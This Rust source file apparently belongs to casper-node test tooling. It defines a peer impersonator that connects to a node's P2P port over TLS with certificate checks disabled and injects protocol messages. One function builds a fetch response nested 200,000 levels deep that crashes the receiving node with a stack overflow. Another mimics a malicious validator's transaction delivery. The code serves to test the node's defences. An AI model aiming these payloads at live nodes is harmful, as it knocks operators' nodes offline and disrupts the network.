use std::{net::SocketAddr, pin::Pin, sync::Arc, time::Duration};

use bincode::Options;
use bytes::Bytes;
use futures::{SinkExt, StreamExt};
use openssl::{
    pkey::{PKey, Private},
    ssl::{Ssl, SslConnector, SslMethod, SslVerifyMode},
    x509::X509,
};
use tokio::net::{TcpListener, TcpStream};
use tokio_openssl::SslStream;
use tokio_util::codec::{Framed, LengthDelimitedCodec};

use casper_types::{
    BlockHash, CLType, CLValue, Chainspec, Deploy, DeployHash, DeployHeader, Digest, EraId,
    ExecutableDeployItem, NamedArg, PublicKey, RuntimeArgs, TimeDiff, Timestamp, Transaction,
    TransactionId, U512,
};

use crate::{
    components::{
        consensus::{ConsensusMessage, SerializedMessage},
        fetcher::{FetchResponse, Tag},
        gossiper::Message as GossipMessage,
        network::Message as NetworkMessage,
    },
    protocol::Message as ProtocolMessage,
    tls,
    types::{transaction::ProposedTransaction, GossipedTransaction, LegacyDeploy},
};

type FramedTls = Framed<SslStream<TcpStream>, LengthDelimitedCodec>;

/// Connects to a running node's P2P port and injects messages,
/// mimicking what a normal peer node would do.
pub(crate) struct MessageInjector {
    framed: FramedTls,
    /// The connection the node dialed back to us on, if we accepted one.
    ///
    /// A node only ever sends messages over connections it initiated itself, so requests the
    /// node makes of us (e.g. to fetch the transactions of a block we proposed) arrive here.
    maybe_dial_back: Option<FramedTls>,
}

impl MessageInjector {
    /// Connects to the node without accepting a connection back, i.e. the node can receive
    /// messages from us but cannot send any.
    pub async fn connect(peer_addr: SocketAddr, chainspec: &Chainspec) -> Self {
        let (cert, key) = tls::generate_node_cert().expect("should generate TLS cert");
        let public_addr = SocketAddr::from(([127, 0, 0, 1], 0));
        let framed = Self::connect_outgoing(peer_addr, chainspec, public_addr, &cert, &key).await;
        MessageInjector {
            framed,
            maybe_dial_back: None,
        }
    }

    /// Connects to the node advertising a listening address, then accepts the connection the
    /// node dials back to us on, so that the node can also send us requests - which can be
    /// answered using [`Self::serve_proposed_transactions`].
    pub async fn connect_accepting_dial_back(peer_addr: SocketAddr, chainspec: &Chainspec) -> Self {
        let (cert, key) = tls::generate_node_cert().expect("should generate TLS cert");
        let listener = TcpListener::bind(SocketAddr::from(([127, 0, 0, 1], 0)))
            .await
            .expect("should bind dial-back listener");
        let public_addr = listener
            .local_addr()
            .expect("should get dial-back listener address");

        let framed = Self::connect_outgoing(peer_addr, chainspec, public_addr, &cert, &key).await;

        let (tcp_stream, _) = tokio::time::timeout(Duration::from_secs(30), listener.accept())
            .await
            .expect("node should dial back within 30 seconds")
            .expect("should accept dial-back connection");
        // Same identity as the outgoing connection, so that the node sees one peer.
        let acceptor =
            tls::create_tls_acceptor(&cert, &key).expect("should build dial-back TLS acceptor");
        let ssl = Ssl::new(acceptor.context()).expect("should create dial-back SSL");
        let mut tls_stream =
            SslStream::new(ssl, tcp_stream).expect("should wrap dial-back in SslStream");
        Pin::new(&mut tls_stream)
            .accept()
            .await
            .expect("dial-back TLS handshake should succeed");
        let mut dial_back = Self::framed(tls_stream, chainspec);
        Self::exchange_handshakes(&mut dial_back, chainspec, public_addr).await;

        MessageInjector {
            framed,
            maybe_dial_back: Some(dial_back),
        }
    }

    async fn connect_outgoing(
        peer_addr: SocketAddr,
        chainspec: &Chainspec,
        public_addr: SocketAddr,
        cert: &X509,
        key: &PKey<Private>,
    ) -> FramedTls {
        let tcp_stream = TcpStream::connect(peer_addr)
            .await
            .expect("should connect TCP to peer");

        // Build a TLS connector matching the node's parameters (TLS 1.3, same cert shape).
        let mut builder =
            SslConnector::builder(SslMethod::tls_client()).expect("should build SSL connector");
        builder
            .set_min_proto_version(Some(openssl::ssl::SslVersion::TLS1_3))
            .expect("should set min TLS version");
        builder
            .set_certificate(cert.as_ref())
            .expect("should set certificate");
        builder
            .set_private_key(key.as_ref())
            .expect("should set private key");
        builder
            .check_private_key()
            .expect("cert and key should match");
        // Accept any peer certificate; we will not verify the server's cert.
        builder.set_verify_callback(SslVerifyMode::PEER, |_, _| true);

        let connector = builder.build();
        let mut ssl_config = connector.configure().expect("should configure SSL");
        ssl_config.set_verify_hostname(false);
        let ssl = ssl_config
            .into_ssl("casper-node")
            .expect("should create SSL");
        let mut tls_stream = SslStream::new(ssl, tcp_stream).expect("should wrap in SslStream");
        Pin::new(&mut tls_stream)
            .connect()
            .await
            .expect("TLS handshake should succeed");

        let mut framed = Self::framed(tls_stream, chainspec);
        Self::exchange_handshakes(&mut framed, chainspec, public_addr).await;
        framed
    }

    fn framed(tls_stream: SslStream<TcpStream>, chainspec: &Chainspec) -> FramedTls {
        let maximum_net_message_size = chainspec.network_config.maximum_net_message_size;
        Framed::new(
            tls_stream,
            LengthDelimitedCodec::builder()
                .max_frame_length(maximum_net_message_size as usize)
                .new_codec(),
        )
    }

    async fn exchange_handshakes(
        framed: &mut FramedTls,
        chainspec: &Chainspec,
        public_addr: SocketAddr,
    ) {
        let handshake = NetworkMessage::<ProtocolMessage>::Handshake {
            network_name: chainspec.network_config.name.clone(),
            public_addr,
            protocol_version: chainspec.protocol_config.version,
            consensus_certificate: None,
            is_syncing: false,
            chainspec_hash: Some(chainspec.hash()),
        };
        let handshake_bytes =
            rmp_serde::to_vec(&handshake).expect("should serialize handshake with MessagePack");
        framed
            .send(Bytes::from(handshake_bytes))
            .await
            .expect("should send handshake");

        tokio::time::timeout(Duration::from_secs(10), framed.next())
            .await
            .expect("should receive remote handshake within 10 seconds")
            .expect("remote handshake stream should not be closed")
            .expect("should read remote handshake frame");
    }

    fn bincode_opts() -> impl Options {
        bincode::options()
            .with_no_limit()
            .with_little_endian()
            .with_varint_encoding()
            .reject_trailing_bytes()
    }

    async fn send_payload(&mut self, msg: NetworkMessage<ProtocolMessage>) {
        let bytes = Self::bincode_opts()
            .serialize(&msg)
            .expect("should serialize payload message with bincode");
        self.framed
            .send(Bytes::from(bytes))
            .await
            .expect("should send payload message");
    }

    /// Sends a crafted `GetResponse { tag: LegacyDeploy, serialized_item }` that triggers
    /// a stack overflow in the victim node.
    ///
    /// Note: `Transaction::deserialize` for binary formats routes through `bytesrepr`
    /// (depth-limited), so the gossip path is protected.  The fetch-response path calls
    /// `bincode::deserialize` (bare free function = fixint encoding) on a `Deploy`
    /// deserialized via serde-derive, which has no depth guard on `CLType`.
    ///
    /// The inner `serialized_item` is built in a dedicated large-stack thread because
    /// the serde-derived `CLType::serialize` is equally recursive.
    pub async fn send_legacy_deploy_get_response_with_deep_cltype(&mut self) -> DeployHash {
        const DEPTH: usize = 200_000;

        let (serialized_item, deploy_hash) = std::thread::Builder::new()
            .stack_size(512 * 1024 * 1024) // 512 MB – enough for DEPTH serde frames in debug
            .spawn(move || {
                use casper_types::testing::TestRng;

                let rng = &mut TestRng::new();

                // Build Option(Option(…Bool)) iteratively on the heap; no stack growth here.
                let mut cl_type = CLType::Bool;
                for _ in 0..DEPTH {
                    cl_type = CLType::Option(Box::new(cl_type));
                }

                let cl_value = CLValue::from_components(cl_type, vec![]);
                let session_args =
                    RuntimeArgs::from(vec![NamedArg::new("x".to_string(), cl_value)]);
                let payment = ExecutableDeployItem::new_standard_payment(U512::from(10_000u64));
                let session =
                    ExecutableDeployItem::new_module_bytes(Default::default(), session_args);
                let header = DeployHeader::new(
                    PublicKey::random(rng),
                    Timestamp::zero(),
                    TimeDiff::from_millis(60_000),
                    1,
                    Digest::hash(b"body"),
                    vec![],
                    "casper-test".to_string(),
                );
                let deploy = Deploy::new(
                    DeployHash::new(Digest::hash(b"deploy")),
                    header,
                    payment,
                    session,
                );
                let deploy_hash = *deploy.hash();

                // The fetcher decodes serialized_item with `bincode::deserialize` (bare free
                // function = fixint encoding).  We must encode the payload the same way.
                let serialized = bincode::serialize(
                    &FetchResponse::<LegacyDeploy, DeployHash>::Fetched(LegacyDeploy::from(deploy)),
                )
                .expect("serialisation in large-stack thread must succeed");
                (serialized, deploy_hash)
            })
            .expect("thread spawned")
            .join()
            .expect("serialisation thread completed");

        self.send_payload(NetworkMessage::Payload(ProtocolMessage::GetResponse {
            tag: Tag::LegacyDeploy,
            serialized_item: Arc::from(serialized_item),
        }))
        .await;
        deploy_hash
    }

    /// Injects `transaction` into the connected node via the gossip protocol.
    ///
    /// Sends a `Gossip(id)` announcement followed by the full `Item` payload,
    /// matching the two-step gossip exchange a real peer would perform.
    pub async fn gossip_transaction(&mut self, transaction: Transaction, block_hash: BlockHash) {
        let gossiped_transaction = GossipedTransaction::new(transaction, block_hash);
        let item_id = gossiped_transaction.accepted_id();

        // Step 1: announce that we hold this transaction ID.
        self.send_payload(NetworkMessage::Payload(
            ProtocolMessage::GossipedTransactionGossiper(GossipMessage::Gossip(item_id)),
        ))
        .await;

        // Give the node time to decide it wants the item before we push it.
        tokio::time::sleep(Duration::from_millis(500)).await;

        // Step 2: send the full transaction body.
        self.send_payload(NetworkMessage::Payload(
            ProtocolMessage::GossipedTransactionGossiper(GossipMessage::Item(Box::new(
                gossiped_transaction,
            ))),
        ))
        .await;
    }

    /// Sends a `GetResponse { tag: ProposedTransaction, serialized_item }` carrying `transaction`.
    ///
    /// This mimics what a peer holding `transaction` (e.g. a malicious block-proposing
    /// validator) sends in response to the `block_validator`'s fetch of a transaction
    /// referenced by a proposed block: it is the wire path that bypasses the normal
    /// `GossipedTransactionGossiper` route used by [`Self::gossip_transaction`].
    pub async fn send_proposed_transaction_get_response(&mut self, transaction: Transaction) {
        let serialized_item = bincode::serialize(&FetchResponse::<
            ProposedTransaction,
            TransactionId,
        >::Fetched(ProposedTransaction::new(
            transaction,
        )))
        .expect("should serialize ProposedTransaction fetch response");

        self.send_payload(NetworkMessage::Payload(ProtocolMessage::GetResponse {
            tag: Tag::ProposedTransaction,
            serialized_item: Arc::from(serialized_item),
        }))
        .await;
    }

    /// Sends a consensus protocol message (e.g. a Zug proposal) for the given era.
    pub async fn send_consensus_message(&mut self, era_id: EraId, payload: SerializedMessage) {
        self.send_payload(NetworkMessage::Payload(ProtocolMessage::Consensus(
            ConsensusMessage::Protocol { era_id, payload },
        )))
        .await;
    }

    /// Answers the node's requests arriving over the dial-back connection until it is closed:
    /// pings are answered with pongs, and `ProposedTransaction` fetches for any of
    /// `transactions` are answered with that transaction, like a proposer holding it would.
    /// All other messages are ignored.
    ///
    /// Panics if this injector was not created with [`Self::connect_accepting_dial_back`].
    pub async fn serve_proposed_transactions(&mut self, transactions: Vec<Transaction>) {
        let mut dial_back = self
            .maybe_dial_back
            .take()
            .expect("should have accepted a dial-back connection");
        while let Some(Ok(frame)) = dial_back.next().await {
            let Ok(msg) =
                Self::bincode_opts().deserialize::<NetworkMessage<ProtocolMessage>>(&frame)
            else {
                continue;
            };
            match msg {
                NetworkMessage::Ping { nonce } => {
                    self.send_payload(NetworkMessage::Pong { nonce }).await;
                }
                NetworkMessage::Payload(ProtocolMessage::GetRequest {
                    tag: Tag::ProposedTransaction,
                    serialized_id,
                }) => {
                    let Ok(requested_id) = bincode::deserialize::<TransactionId>(&serialized_id)
                    else {
                        continue;
                    };
                    if let Some(transaction) = transactions
                        .iter()
                        .find(|transaction| transaction.compute_id() == requested_id)
                    {
                        self.send_proposed_transaction_get_response(transaction.clone())
                            .await;
                    }
                }
                _ => {}
            }
        }
    }
}
